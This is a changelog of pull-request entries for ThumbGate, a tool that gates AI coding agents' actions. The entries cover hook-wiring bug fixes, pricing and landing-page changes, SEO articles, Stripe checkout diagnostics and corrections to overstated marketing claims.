- [#2078](https://github.com/IgorGanapolsky/ThumbGate/pull/2078) [`1f01c75`](https://github.com/IgorGanapolsky/ThumbGate/commit/1f01c75731a89229fbd4c93f9fbc8e1181174378) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(landing): flip the hero CTA on `public/index.html` from "Get Pro — $19/mo" to "Talk to me — Workflow Hardening Sprint →" pointing at the existing `#workflow-sprint-intake` anchor. Pro/Team tiers below the fold are untouched and still convert via `/checkout/pro`. Aligns the highest-traffic landing surface with the actual buyer ICP (platform / devex leaders who buy fixed-scope engagements, not $19/mo self-serve).

  Adds `docs/marketing/buyer-list-real-humans-2026-05-14.md`, `docs/marketing/buyer-list-send-ready-2026-05-14.md`, `docs/marketing/bluesky-quote-tns-2026-05-14.md` — outreach drafts, not runtime files.

- [#2253](https://github.com/IgorGanapolsky/ThumbGate/pull/2253) [`a49ac2f`](https://github.com/IgorGanapolsky/ThumbGate/commit/a49ac2fdc7383c72d83b543e7e45fa448a631db1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add regression test for a previously-shipped class of bug where ThumbGate's hook command builders dropped the subcommand on the fast path (`exec "$BIN"` instead of `exec "$BIN" "<subcommand>"`). When the runtime binary existed (always, after first install), Claude Code would exec bare `thumbgate`, which prints the help screen — that help became users' statusline; the gate-check/cache-update/session-start/hook-auto-capture hooks became silent no-ops; and re-running `thumbgate init` would silently reinstall the broken settings.

  The bug is already fixed in current source (`scripts/published-cli.js` correctly includes `${escapedArgs ? \` ${escapedArgs}\` : ''}` on both branches). These tests lock the behavior in:
  - `tests/published-cli.test.js` — three new tests asserting the fast-path _independently_ contains the subcommand, that every hook subcommand appears exactly twice (once per branch), and that `preferInstalled=false` keeps the subcommand on its exec line.
  - `tests/hook-runtime-subcommands.test.js` (new) — higher-level guard over `statuslineCommand`, `preToolHookCommand`, `userPromptHookCommand`, `sessionStartHookCommand`, `cacheUpdateHookCommand`. Asserts each result contains its subcommand AND never matches the `exec PATH` pattern without a subcommand argument.

  Together these prevent future refactors of `resolveCliCommand` from re-introducing the bug class even on new branches (Volta shim, source checkout, additional builders).

- [#2252](https://github.com/IgorGanapolsky/ThumbGate/pull/2252) [`2a88b24`](https://github.com/IgorGanapolsky/ThumbGate/commit/2a88b2450c31fce70a33938eb6c2eedb9a530feb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add mandatory implementation notes system: `.claude/implementation-notes/` directory for per-task decision logs, new CLAUDE.md section mandating their use, and new hard-won lesson from the 2026-05-20 deploy root-cause misdiagnosis. Adopted from @trq212's prompting pattern for keeping the CEO in the loop on decisions, tradeoffs, and corrections during multi-step tasks.

- [#2234](https://github.com/IgorGanapolsky/ThumbGate/pull/2234) [`e00b400`](https://github.com/IgorGanapolsky/ThumbGate/commit/e00b4000d04e9da72ebb1bbd9a6f34155e007a25) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix `thumbgate init` to auto-detect and wire Claude Code.

  The platform-detection loop in `init` listed Codex, Gemini, Amp, Cursor, ForgeCode and Cline but had no Claude Code entry — so running `thumbgate init` inside Claude Code silently skipped the flagship agent, printing no status and wiring no hooks unless `--agent claude-code` was passed explicitly.

  `init` now detects Claude Code (`which claude` / `~/.claude`) and wires it through the shared `wireHooks` path like every other agent. `setupClaude()` (used by `thumbgate install`) now delegates gate-hook wiring to that same path, so `init`, `init --agent claude-code`, and `install` all produce the identical hook set — including the PreToolUse pre-action gate, which `install` previously omitted entirely. `thumbgate --version` / `-v` now prints the package version instead of `Unknown command`.

- [#2143](https://github.com/IgorGanapolsky/ThumbGate/pull/2143) [`60c421a`](https://github.com/IgorGanapolsky/ThumbGate/commit/60c421ad1f11b96b96b5515dc750bcb4d888d460) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Removes the "82% token savings" specific claim from the landing-page feature list. The 82% figure comes from a generic per-skill formula in `scripts/skill-packs.js` (`Math.round((1 - l1Chars/totalChars) * 100)`) — the actual savings vary per skill pack. No benchmark file substantiates 82% as an aggregate or median, so the specific number was an unverifiable trust signal.

  Replaced with a mechanism description that points readers to the metric source:

  > "Progressive Disclosure — 3-tier L1/L2/L3 loading cuts skill-pack token cost per the disclosureSavings metric in scripts/skill-packs.js"

  Same class of fix as PR [#2137](https://github.com/IgorGanapolsky/ThumbGate/issues/2137) (false `/checkout/pro` claims). Adheres to the CLAUDE.md Honesty Protocol: code-shipped ≠ outcome-achieved; verifiable numbers only on buyer-facing surfaces.

- [#2113](https://github.com/IgorGanapolsky/ThumbGate/pull/2113) [`97a59e4`](https://github.com/IgorGanapolsky/ThumbGate/commit/97a59e42569240fbabce75170fe99ee4c48aad30) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - New article: `/learn/agent-swarms-shared-gates` — explains why multi-agent swarms pay N&times; the token cost on every repeated mistake without shared safety memory, and how a single MCP gate layer makes Opus, GPT, and Gemini fail the same way only once.

  Captures real search intent ("agent swarm token cost", "multi-agent shared memory", "agent swarm shared state") and grounds the claim in ThumbGate's actual architecture: one feedback dir, one PreToolUse hook, model-agnostic pattern matching, JSONL append-only feedback log that handles concurrent captures from multiple agents.

  Honest framing: explicitly states what a shared gate layer does NOT solve (work routing, model selection, load balancing — that's the swarm framework's job). Linked from the learn index.

- [#2148](https://github.com/IgorGanapolsky/ThumbGate/pull/2148) [`c353b56`](https://github.com/IgorGanapolsky/ThumbGate/commit/c353b56650574fbfd71bf5705d8dc6a9652d237e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - New article: `/learn/claude-code-goal-with-rubrics` — connects Min Choi's [viral /goal pattern tweet](https://x.com/minchoi/status/2054763842521960728) (Claude Code's `/goal` command is way more powerful when you stop treating it like a todo: clear goal, measurable success, shown proof, hard limits) to ThumbGate's existing `scripts/rubric-engine.js`.

  The 4-field pattern Min Choi posted is exactly the shape ThumbGate's rubric-engine already enforces at gate-fire time. The article shows the mapping:
  - Clear goal → `rubric.goal`
  - Measurable success → `rubric.verification.check`
  - Shown proof → `rubric.verification.evidence`
  - Hard limits → `rubric.budget` (tied to `budget-guard.js`)

  Captures real search intent for "claude code /goal command", "verifiable AI agent outcomes", "agent rubric pattern". Linked from `/learn` index card.

- [#2268](https://github.com/IgorGanapolsky/ThumbGate/pull/2268) [`54006eb`](https://github.com/IgorGanapolsky/ThumbGate/commit/54006eb54aa9f7ef3470fea9347f2d6c81fd2d7a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix /lessons stat-card clicks that appeared to do nothing — switchTab() now scrolls the active tab content into view so the user sees a visible response. Without scrollIntoView, clicking "Active Rules" / "Critical" / "Actions Blocked" / "Approval Trend" was a silent no-op from the user's POV: the handler fired and the tab class flipped, but the tab content was below the fold and the page never scrolled to it. CEO reported the bug; verified the silent-handler symptom by inspection.

  Also: 17 new Playwright E2E tests in `tests/e2e/lessons-page-clickability.spec.js` cover EVERY deterministic clickable surface on /lessons — 4 stat tiles, 3 tab headers, 4 rules filter buttons, 3 timeline filter buttons, 2 nav anchors, plus a render assertion. Each tile click test asserts the tab content is in-viewport after click (catches future scrollIntoView regressions). Closes the E2E coverage gap from PR [#2242](https://github.com/IgorGanapolsky/ThumbGate/issues/2242) (which only tested the dashboard stat cards, not the lessons-page tiles).

- [#2084](https://github.com/IgorGanapolsky/ThumbGate/pull/2084) [`62e7d65`](https://github.com/IgorGanapolsky/ThumbGate/commit/62e7d65803bb2d65ed2da174933b47922020988d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add top-level `Organization` JSON-LD block to the landing page so Google's TurboQuant entity index (and AI Overviews) can recognize ThumbGate as a distinct entity with founder, logo, and canonical `sameAs` profiles (GitHub repo, npm package, founder profile). Previously the only Organization markup was embedded as `provider` inside the Workflow Sprint Service block — embedded providers are less reliable entity signals than a standalone Organization node.

  Conservative `sameAs` — only verified, ThumbGate-owned URLs (no speculative social profile claims).

- [#2093](https://github.com/IgorGanapolsky/ThumbGate/pull/2093) [`1d4c76f`](https://github.com/IgorGanapolsky/ThumbGate/commit/1d4c76f5064e721946cdaf5c16473f1e7b8d0b7e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix `/pricing` contradiction: the previously shipped page collapsed two distinct products ("Sprint Diagnostic" $499 and "Workflow Hardening Sprint" $1500) into a single "$499 Sprint" card. Buyer arriving from the homepage hero — which correctly distinguishes "$499 diagnostic, $1500 sprint, $3,997 governance setup" — would see different numbers on adjacent pages.

  This rewrites `/pricing` as the single source of truth with all six paid paths visible:
  - **$1,500** Workflow Hardening Sprint (full engagement, hero card)
  - **$499** Sprint Diagnostic (proof-pack on-ramp)
  - **$0** Free CLI
  - **$19/mo · $149/yr** Pro
  - **$49/seat/mo** Team (3-seat min, $147/mo)
  - Micro-purchase row: $1 first failure rule, $19 quick read, $99 workflow teardown

  Each card has a direct Stripe Payment Link (or `/go/*` tracked-link router) so a buyer landing from any inbound channel can complete checkout in one click without leaving the pricing page.

- [#2116](https://github.com/IgorGanapolsky/ThumbGate/pull/2116) [`c6e3699`](https://github.com/IgorGanapolsky/ThumbGate/commit/c6e36991114599cddaf1771c989221f64e6deb51) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - `/pricing` rebuilt SaaS-first. The previous version led with the **$1,500 Workflow Hardening Sprint as the hero card** and demoted Pro/Team to `cta-secondary` styling — actively working against $19/mo self-serve conversion. A buyer who clicked "Pricing" in the nav landed on a consulting upsell.

  New structure:
  - Hero card (blue accent, "Most popular" badge): **Pro $19/mo** with primary CTA
  - Flanking cards: **Free CLI** ($0) and **Team** ($49/seat)
  - Consulting ($499 diagnostic / $1,500 sprint / $97 kit) collapsed into a `<details>` element below the grid

  Self-serve checkout on every paid plan — the lede now reads "Three tiers. Pick the one that matches your scale. Self-serve checkout on every paid plan — no calls" instead of "Six paths to ThumbGate. Pick by what you need."

  All 126 existing tests in `tests/api-server.test.js` still pass, including the `pricing page is the single source of truth` test that pins every tier name + price + CTA route. No revenue surface lost — the $499/$1,500/$97 paths still convert through the same mailto and Stripe Payment Link, just behind one click.

- [#2245](https://github.com/IgorGanapolsky/ThumbGate/pull/2245) [`ea7053f`](https://github.com/IgorGanapolsky/ThumbGate/commit/ea7053f75ef3a290fdd2274d7cddc2952bbecf72) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Improve Railway deploy reliability: fix deploy-scope false positive when BEFORE_SHA is unreachable in shallow clone, reduce health check window from 20 minutes to 6 minutes (matching Railway's 300s healthcheck timeout), simplify concurrency group, add explicit timeout to health verification step.

- [#2099](https://github.com/IgorGanapolsky/ThumbGate/pull/2099) [`920f571`](https://github.com/IgorGanapolsky/ThumbGate/commit/920f571ad2f4fdd082623c371acb464193c73f35) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - README + LAUNCH_POSTS docs honesty pass triggered by [r/ClaudeCode comment thread](https://www.reddit.com/r/ClaudeCode/comments/1tc2k1z/comment/oll1dua/). Three corrections:
  1. **"No LLM in enforcement" needs the qualifier.** Layer 2 description now distinguishes the deterministic runtime gate decision (literal pattern + AST + scoped lookup, zero LLM) from offline retrieval (local CPU-only `bge-small` embeddings via LanceDB — a model, but no external API call and no inference cost beyond CPU).
  2. **Thompson Sampling does NOT select rules.** Old framing said "Thompson Sampling for adaptive rule selection" / "multi-armed bandit rule selection" which implied the bandit decides whether a rule fires. Corrected: TS tunes per-rule confidence weights for soft-gating rules. Hard rules ("block force-push to main") always fire deterministically — bandit exploration would be terrifying for hard rules.
  3. **Cross-agent propagation + learning loop is the lead differentiator vs hand-rolled hooks.** Layer 4 description now explicitly answers "why ThumbGate over Claude Code's `permissions.deny` or a custom `PreToolUse` script": (a) checks propagate cross-agent over MCP — thumbs-down on Cursor blocks the same pattern on Claude Code, Codex, Gemini in the next session; (b) every feedback event becomes a fresh rule and tunes existing ones, so the corpus sharpens without an operator hand-writing patterns for every new mistake shape.

- [#2101](https://github.com/IgorGanapolsky/ThumbGate/pull/2101) [`6a145b7`](https://github.com/IgorGanapolsky/ThumbGate/commit/6a145b737b073091bf47e6b125d201bb2264c7ba) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix broken README hero line. The README has shown `**Stop paying $ for the same AI mistake.**` since 2026-04-26 — a stray `$` placeholder that was never filled in. The canonical product line elsewhere on the site is `Stop paying for the same AI mistake twice` (matches `<title>` tag on the homepage). This PR aligns the README hero to that exact phrasing.

  Caught by a self-critique pass during a bug-hunt session. The placeholder had been live on the public GitHub README for almost three weeks.

- [#2161](https://github.com/IgorGanapolsky/ThumbGate/pull/2161) [`d3e2c67`](https://github.com/IgorGanapolsky/ThumbGate/commit/d3e2c6738f88be4254ba01fb522ff3f6b97aaba4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Regulated-industries reframe — riding the GitLab/New Stack build-vs-buy thesis into a higher-ACV ICP.

  **Trigger:** GitLab Field CTO Bryan Ross published "[The hidden cost of build vs. buy for agentic AI in regulated industries](https://thenewstack.io/agentic-ai-build-buy/)" in The New Stack on 2026-05-15, putting a $1.4M / 18-month price tag on DIY agentic AI platforms. The piece names the orchestration layer as the real complexity but does not name the execution-boundary layer underneath. That gap is ThumbGate.

  **Shipped in this PR:**
  - **New learn article** `/learn/regulated-agent-execution-boundary` — companion piece citing Ross's article, extending the build-vs-buy frame to the execution-boundary layer. SEO-targeted at DORA / EU AI Act / "agentic AI build vs buy" / "agent execution boundary" queries. Linked from `learn.html` at the top of the article grid.
  - **Regulated pricing tier** on `/` — full-width card below the existing 3-tier grid (Free / Pro / Team). Contact-sales surface, not self-serve, with workflow-scoped pricing anchor ($4,800/mo + $7,500 sprint) and DORA/EU AI Act evidence packaging language. Targets banking, insurance, healthcare, public sector. Posthog + first-party telemetry events wired for `regulated_intake_started`.
  - **Outreach draft** `reports/outreach/bryan-ross-gitlab-2026-05-18.md` — LinkedIn + email + public-comment variants for warm outreach to Bryan Ross. Citation-anchored, partnership/integration angle, no pitch. CEO approval required before send per `CLAUDE.md` outbound directive.
  - **Sales anchor library** `docs/marketing/sales-anchors-2026-05.md` — reusable copy snippets for the $1.4M anchor across LinkedIn, email, Reddit, and discovery calls, with ICP gating signals and a 6-month half-life on the citation.

  **ROI thesis:** Pro at $19/mo is the right wedge for solo devs and small consultancies. Regulated at $4,800/mo is a 250× ACV step for buyers with audit pressure. Even a single Regulated close at the floor price exceeds the entire Pro pipeline target for the quarter. The companion piece is also a backlink and SEO play against terms ("agentic AI build vs buy", "DORA agent compliance") with no existing competitor content.

  No existing tests broken. Pricing grid still asserts 3 self-serve tiers; the Regulated card is structurally outside the grid and does not interfere with `pricing page is the single source of truth` assertions.

- [#2267](https://github.com/IgorGanapolsky/ThumbGate/pull/2267) [`ff9adf9`](https://github.com/IgorGanapolsky/ThumbGate/commit/ff9adf923c900d8b044e9f181d805666672a6f4a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Revert the graceful shutdown listener cleanup after production verification showed the cleanup path could leave Railway without a healthy running container.

- [#2243](https://github.com/IgorGanapolsky/ThumbGate/pull/2243) [`f52ef0b`](https://github.com/IgorGanapolsky/ThumbGate/commit/f52ef0b6db435c7ef41869d865040ae01303bd10) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix workflow sentinel to checkpoint (warn) background customer-system actions before hard-deny threshold. Previously, risk drivers from background agent + customer system action could push the score past 0.86, triggering a hard deny that blocked legitimate automated workflows.

- [#2258](https://github.com/IgorGanapolsky/ThumbGate/pull/2258) [`689b215`](https://github.com/IgorGanapolsky/ThumbGate/commit/689b215bd3c7b030a963c3a41b284a843c735d8f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Soften public-facing Cursor Marketplace claims while the listing is still in review.

  The Cursor Marketplace submission was filed 2026-05-19 via `cursor.com/marketplace/publish`, but Cursor has not yet completed manual review and `cursor.com/marketplace/thumbgate` currently returns 404. Public marketing copy was implying the plugin is already live on the Marketplace, which could mislead visitors. The runtime install path (`npx thumbgate init --agent cursor`) works today and is unaffected — only the Marketplace LISTING is pending.

  Files softened:
  1. **`public/index.html`** — the "🎯 Cursor plugin" compat card (line ~931) gained a "(Marketplace review pending)" suffix and the body now explicitly states the runtime install works today via `npx thumbgate init --agent cursor` while the Marketplace listing is awaiting Cursor's manual review. The "What AI agents and editors does this work with?" FAQ (line ~1411) was updated for the same nuance — Cursor plugin bundle installs today via the npx command, in-app Marketplace discoverability is pending.

  2. **`public/agent-manager.html`** — the Plugin marketplace row in the ICP mapping table (line 79) now annotates "Cursor extension" with the review-pending status and the working runtime install path.

  3. **`public/llm-context.md`** — the Plugin marketplace bullet under the Agent Manager section (line 241) was softened with the same annotation so AI crawlers and LLM context surfaces don't quote the optimistic version.

  4. **`docs/CURSOR_PLUGIN_OPERATIONS.md`** — added a Positioning rules bullet codifying the "Marketplace listing pending Cursor's review" wording requirement so future copy edits stay honest until Cursor approves. The runtime install path (`npx thumbgate init --agent cursor`) remains the safe-to-promote install path.

  Auto-generated revenue-pack files (`docs/marketing/cursor-marketplace-revenue-pack.{md,json}`) were intentionally NOT hand-edited — they regenerate from `scripts/cursor-marketplace-revenue-pack.js --write-docs`.

- [#2085](https://github.com/IgorGanapolsky/ThumbGate/pull/2085) [`460e254`](https://github.com/IgorGanapolsky/ThumbGate/commit/460e25459fba5f86f9c039b82e86885903399f41) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Ship `/learn/spec-driven-development` — landing page positioning ThumbGate as the runtime enforcement layer for spec-driven development. The spec-driven workflow (mission.md / tech-stack.md / roadmap.md constitution plus per-feature plan / requirements / validation) is rising as an alternative to vibe coding, but the spec only works if the agent cannot drift outside it. Page makes that gap explicit and positions ThumbGate as the "bailiff" enforcing the spec at the PreToolUse hook layer.

  SEO angle: "spec-driven development" + "AI agent spec enforcement" are growing search terms with low competition for the enforcement-layer framing.

- [#2156](https://github.com/IgorGanapolsky/ThumbGate/pull/2156) [`d9e35c5`](https://github.com/IgorGanapolsky/ThumbGate/commit/d9e35c50820440962ae8fa3a4a089ba75681e251) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix: natural Workflow Hardening Sprint URLs (`/sprint`, `/workflow-hardening`, `/workflow-hardening-sprint`, `/workflow-sprint`, and `.html` variants) now 302-redirect to the canonical `/#workflow-sprint-intake` anchor instead of returning a hostile JSON 401 (`urn:thumbgate:error:unauthorized`).

  Recipients of outbound messages mentioning "the workflow hardening sprint" who typed the natural URL were being silently bounced. Live probe on 2026-05-18 confirmed the 401 response on all four URL variants on production.

  Mirrors the existing `/services` → `/#workflow-sprint-intake` redirect pattern. 8 new redirect assertions added to `tests/public-static-assets.test.js`.

- [#2100](https://github.com/IgorGanapolsky/ThumbGate/pull/2100) [`f92d3c5`](https://github.com/IgorGanapolsky/ThumbGate/commit/f92d3c58e0706b4c96d82f29915aa5fcf7271f9a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/stripe-business-identity-probe.js` — what does the buyer actually see on the Stripe-hosted checkout page?

  The stripe-checkout-diagnostic from PR [#2097](https://github.com/IgorGanapolsky/ThumbGate/issues/2097) revealed the failure mode is buyer-bail-at-Stripe-page (100 sessions, 100% open/expired, 100% no customer email, zero payment*intent errors). That means buyers are seeing something on the Stripe page in the first 3 seconds that makes them close the tab. The diagnostic doesn't pull the \_identity surface* — what name/logo/description/statement_descriptor the merchant actually has configured. This probe does.

  Pulls every Stripe-side field that contributes to brand recognition on the checkout page:
  - `account.business_profile.{name, url, support_email, product_description, mcc}` — buyer-facing merchant identity
  - `account.settings.payments.statement_descriptor` — what shows on the card statement after purchase
  - `account.settings.card_payments.statement_descriptor_prefix`
  - `account.settings.branding.{logo, icon, primary_color, secondary_color}` — visual continuity from thumbgate.ai → Stripe page
  - `paymentLinks.list` per-link config: `active`, `submit_type`, `billing_address_collection`, `phone_number_collection`, custom_text presence, metadata keys
  - Diagnoses each missing field as `critical` / `warning` / `info` with a specific message about what the buyer will see (or not see) as a result.

  Wired into the Daily Revenue Loop workflow as a new step between unified-rollup and external-customer-audit. Outputs markdown + JSON to `reports/revenue/stripe-business-identity.*` plus a GitHub Actions job-summary section.

  12 unit tests cover identity field extraction (with and without business_profile / branding / payments / card_payments sections), gap diagnosis (critical on missing name, warning when name doesn't contain "ThumbGate", info on missing URL / support_email), Payment Link summary extraction, Payment Link gap diagnosis (critical on inactive Payment Link still on file, warning on phone-collection friction), the runProbe end-to-end happy path, and unconfigured-Stripe degradation.

- [#2097](https://github.com/IgorGanapolsky/ThumbGate/pull/2097) [`ef92c9d`](https://github.com/IgorGanapolsky/ThumbGate/commit/ef92c9d19d448d4c4ad63e421b32c68607813880) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/stripe-checkout-diagnostic.js` — answers the question raised by the external-customer-audit (PR [#2095](https://github.com/IgorGanapolsky/ThumbGate/issues/2095)): WHY are 1000 lifetime checkout sessions producing 0 completed payments? The unified rollup reports the count but not the cause. This script pulls real Stripe API data for the cause.

  Diagnostic surface:
  1. Checkout session terminal-status breakdown (complete / expired / open / ...) plus payment_status distribution.
  2. PaymentIntent `last_payment_error` rollup by code, type, and decline_code — distinguishes "buyer abandoned at email step" from "card declined" from "fraud rule fired."
  3. Stripe Account health: `details_submitted`, `charges_enabled`, `payouts_enabled`, `requirements.disabled_reason`, `currently_due`, `past_due`, `pending_verification` arrays — the explicit fields blocking the account from normal processing.
  4. Webhook endpoint inventory — flags the perception-risk case where checkouts complete on Stripe but our local ledger never sees them because no webhook is wired.
  5. Recent-20-sessions table with cross-linked payment_intent error data so the operator can see the most recent failure modes in one view.

  The markdown report includes a top-to-bottom diagnosis ranking: if `charges_enabled = false` it names that as the binding blocker before anything else; if zero payment intents have errors but many sessions exist, it names buyer abandonment as the diagnosis; if no webhooks are configured, it warns that "0 completions" may be undercounted.

  Wired into the Daily Revenue Loop workflow alongside the unified rollup and the external-customer audit. Outputs both markdown and JSON to `reports/revenue/stripe-checkout-diagnostic.*` and a GitHub job-summary section.

  9 unit tests with an injected fake Stripe client cover argument parsing, status / payment-status / error-code bucketing, the binding-blocker diagnosis path, the missing-webhook flag, recent-sessions table rendering with PI error codes, and the uniform-abandonment-without-errors diagnosis.

- [#2073](https://github.com/IgorGanapolsky/ThumbGate/pull/2073) [`8d61192`](https://github.com/IgorGanapolsky/ThumbGate/commit/8d61192b76d2540b96684cba55f41a5478504d32) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Swap the 5 hardcoded `buy.stripe.com/*` URLs in `src/api/server.js` to the new Payment Links generated by today's catalog-bootstrap dispatch (run 25883541719). The previous links resolved to ad-hoc Stripe-created products with no consistent naming; the new ones are wired to the persistent ThumbGate-branded products (`metadata.thumbgate_tier=*`) with per-tier thumbnails, so buyers landing on the Stripe page now see "ThumbGate — Workflow Sprint" with the ThumbGate icon instead of an unbranded $1,500 line item.

- [#2092](https://github.com/IgorGanapolsky/ThumbGate/pull/2092) [`2f89fd6`](https://github.com/IgorGanapolsky/ThumbGate/commit/2f89fd6ff0cbdd1980720f3d756e995b0bef2544) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `GET /v1/telemetry/export` — operator-key-gated endpoint that returns recent raw telemetry-pings + funnel-events rows so the Daily Revenue Loop CI can pull first-party event data off the Railway container and join CTA-click attribution into the unified revenue rollup. Closes the third gap surfaced in the 2026-05-15 audit (Plausible reports pageview→pageview, Stripe reports charges, but the pageview→CTA-click handoff lives in `.thumbgate/telemetry-pings.jsonl` on Railway with no export path).

  Endpoint contract:
  - Auth: `THUMBGATE_OPERATOR_KEY` or the admin `THUMBGATE_API_KEY` (same auth shape as `/v1/billing/summary`).
  - Query params: `since` (ISO8601, default last 24h), `limit` (default 1000, hard cap 10000), `source` (`telemetry` | `funnel` | `both`, default `both`).
  - Returns `{ generatedAt, since, limit, source, telemetry: { rows, truncated, totalAfterSince }, funnel: { rows, truncated, totalAfterSince } }`.
  - Truncation keeps the MOST RECENT rows (slice(-limit)) and signals via `truncated: true`.
  - Graceful: missing JSONL files return `rows: []`, never a crash.

  12 integration tests cover both auth paths, both rejection paths, every query parameter, the since-window filter, the truncation behavior, the hard-cap clamp, the negative-limit fallback, and the stable response schema.

- [#2090](https://github.com/IgorGanapolsky/ThumbGate/pull/2090) [`7e0e77d`](https://github.com/IgorGanapolsky/ThumbGate/commit/7e0e77d261cc986224e2342871cae69bcb89baa5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `scripts/unified-revenue-rollup.js` — single script that joins Stripe live status (cash, MRR, lifetime revenue, checkout completion) with Plausible web analytics (visitors, pageviews, traffic sources) and projects the join onto the seven public revenue surfaces (`/`, `/pricing`, `/case-studies`, `/compare/heidi`, `/learn/spec-driven-development`, `/pro`, `/go/teams`).

  Closes the audit gap surfaced on 2026-05-15 where the previous `revenue-status.js` only did a binary "is Plausible installed on the page" check and `analytics-latest.md` had gone two days stale. The new rollup is wired into the Daily Revenue Loop workflow (`.github/workflows/daily-revenue-loop.yml`) so a fresh `reports/revenue/unified-rollup-latest.md` is produced every run, and the markdown is also surfaced into the GitHub Actions job summary for at-a-glance review.

  The script degrades gracefully when STRIPE_SECRET_KEY or PLAUSIBLE_API_KEY are missing — every absence becomes a labelled gap line, never a crash — so the same script is safe to run locally or in CI with partial secrets.

  Diagnostics flag "funnel leak" patterns: traffic-on-/pricing-with-$0-balance and traffic-on-/case-studies-with-zero-checkouts. These are info-level signals, not warnings — they describe state, they do not claim revenue.

  14 tests cover: surface list completeness, arg parsing, Plausible-page-to-surface join with zero-fill, diagnostics-firing-rules, markdown rendering (positive and degraded paths), and the gather/build wiring with a fake Plausible API + injected stripe-live-status module.

- [#1977](https://github.com/IgorGanapolsky/ThumbGate/pull/1977) [`0bf50bc`](https://github.com/IgorGanapolsky/ThumbGate/commit/0bf50bc58b5c8e5f1aed7816f8a3f2e66f54bc68) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `.github/workflows/verify-deploy-comment.yml` which runs after the `Deploy to Railway` workflow finishes for `main` pushes. It polls `/health` for up to 8 minutes waiting for the production `buildSha` to match the merge commit, probes `/`, `/health`, `/dashboard`, and every newly added `public/learn/*.html` or `public/guides/*.html` route in the merge diff, then posts a single comment back on the PR that introduced the merge — with the buildSha match, the `/health` JSON snapshot, and the per-route HTTP codes. Codifies the CLAUDE.md deployment-verification gate (no claiming "deployed" without `/health` evidence) as automation rather than a human checklist.

- [#2089](https://github.com/IgorGanapolsky/ThumbGate/pull/2089) [`ac34782`](https://github.com/IgorGanapolsky/ThumbGate/commit/ac347828825bfad4e96d7a135ba497cb4210dc5c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Wire `/pricing` and `/case-studies` into the homepage top-nav so buyers landing on `thumbgate.ai` can reach the canonical pricing and proof surfaces in one click. Previously the "Pricing" link pointed to an in-page anchor (`#pricing`) — the dedicated `/pricing` page shipped in PR [#2068](https://github.com/IgorGanapolsky/ThumbGate/issues/2068) was reachable only via direct URL. `/case-studies` (PR [#2067](https://github.com/IgorGanapolsky/ThumbGate/issues/2067), currently Aiventyx-only) had no entry at all.

- [#2147](https://github.com/IgorGanapolsky/ThumbGate/pull/2147) [`a7dc07c`](https://github.com/IgorGanapolsky/ThumbGate/commit/a7dc07cd8e1a41d9a023572d31354a714ec1c513) Thanks [@dependabot](https://github.com/apps/dependabot)! - Bumps `ws` from 8.20.0 to 8.20.1 (Dependabot). Patch-level transport-layer dep used by the local MCP stdio server. No public API changes.

- [#2170](https://github.com/IgorGanapolsky/ThumbGate/pull/2170) [`75eba2a`](https://github.com/IgorGanapolsky/ThumbGate/commit/75eba2a46ad1ccdc7e0ad3cb883f38b320b41ecb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - **Stops the source of the 2,251 zombie Stripe checkout sessions** surfaced by the 2026-05-19 diagnostic (98.2% expired, 0 email captured, $147 amounts).

  Root cause was two independent leaks creating sessions on every visit:
  1. **`public/index.html:1299`** — the "Start 3-seat Team — $147/mo" landing-page link hardcoded `&confirm=1` in the URL. Every crawler that hit the landing page followed this link → `/checkout/pro?confirm=1` → live Stripe `cs_live_*` session creation. Matches the `$147` amount on most expired sessions in the diagnostic. Fix: drop `confirm=1` from the link. Crawlers + humans now land on the interstitial (same flow as the $19 Pro path).

  2. **`scripts/revenue-observability-doctor.js:84`** — the prod healthcheck GETs `/checkout/pro?confirm=1` to verify the redirect contract. Daily-revenue-loop cron runs this script. Each tick = one zombie session. Fix: drop the confirm-path probe; the interstitial-body check on `/checkout/pro` already proves the deflection is live, and the post-deflection confirm path is covered by `checkout-bot-guard` integration tests.

  Doctor return shape preserved (`result.confirm.status / redirects / location`) for downstream consumers; values are now `null` and `probeDisabled: true` flag set. Test rewritten with a regression guard: throws if any future fetch from the doctor includes `confirm=1`.

  5/5 doctor tests pass. Public-landing tests pass.

- [#2181](https://github.com/IgorGanapolsky/ThumbGate/pull/2181) [`2ca74a0`](https://github.com/IgorGanapolsky/ThumbGate/commit/2ca74a0a9ae788d650afd60d9e64bd894c6f87d2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Stop bots from burning `cs_live_*` Stripe sessions by following the `confirm=1` link inside the checkout interstitial.

